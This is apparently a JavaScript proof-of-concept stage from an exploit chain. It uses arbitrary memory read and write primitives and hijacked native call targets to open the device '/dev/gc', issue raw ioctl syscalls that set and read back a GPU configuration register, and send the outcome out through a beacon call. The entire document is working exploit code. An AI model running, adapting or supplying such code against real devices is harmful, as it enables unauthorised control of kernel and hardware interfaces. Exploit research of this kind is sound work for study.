// probe297 — minimal SET_CONFIG_REG validation (smallest POC, to survive arm_capture).
// R0 open; R1 frame SET 0x226e=0x12345678; R2 read oracle.
globalThis.POC_ROUNDS=3;
let P,F,ro,fd=-1,sr=-2,rr=-2,dec=-1,e=-9;
function poc_prepare(){
 const s='/dev/gc';P=malloc(8);for(let i=0;i<s.length;i++)write8(P+i,s.charCodeAt(i));write8(P+s.length,0);
 F=malloc(72);ro=malloc(16);for(let i=0;i<72;i++)write8(F+i,0);
 write32(F+0x30,0x80000000);write32(F+0x34,0x80000000);write32(F+0x38,0xc0011000);
 write32(F+4,0xc0016800);write32(F+8,0x26e);write32(F+0xc,0x12345678);
 write32(F+0x10,0xc0031000);
}
function u64(a){const b=native_context.stage.backing;return BigInt(stage_view.getUint32(a-b,true))|(BigInt(stage_view.getUint32(a-b+4,true))<<32n);}
function poc_run(){
 const t=native_context.targets,R=globalThis.POC_ROUND;
 if(R===0)return[{rax:5,address:t.syscall_wrapper,args:[P,2],tag:'o'},{address:t.errno_fn,args:[],tag:'e'}];
 if(R===1)return[{rax:54,address:t.syscall_wrapper,args:[fd,0xc0488131,F],tag:'f'},{address:t.errno_fn,args:[],tag:'e'}];
 return[{rax:54,address:t.syscall_wrapper,args:[fd,0x40108129,ro],tag:'r'},{address:t.errno_fn,args:[],tag:'e'}];
}
function poc_done(){
 const v=globalThis.POC_PREV,R=globalThis.POC_ROUND;
 if(R===0){fd=v[1]===null?-1:Number(BigInt.asIntN(64,v[1]));return false;}
 if(R===1)sr=v[1]===null?-2:Number(BigInt.asIntN(64,v[1]));
 else{rr=v[1]===null?-2:Number(BigInt.asIntN(64,v[1]));dec=Number((u64(ro)>>8n)&0xffffffffn);}
 try{e=read_uint32(read_memory(Number(BigInt.asIntN(64,v[2])),4,'e'),0);}catch(x){e=-3;}
 return R+1>=3;
}
function poc_finish(){beacon('P297',`fd=${fd}|set=${sr}|read=${rr}|r226e=0x${(dec>>>0).toString(16)}|e${e}`);}
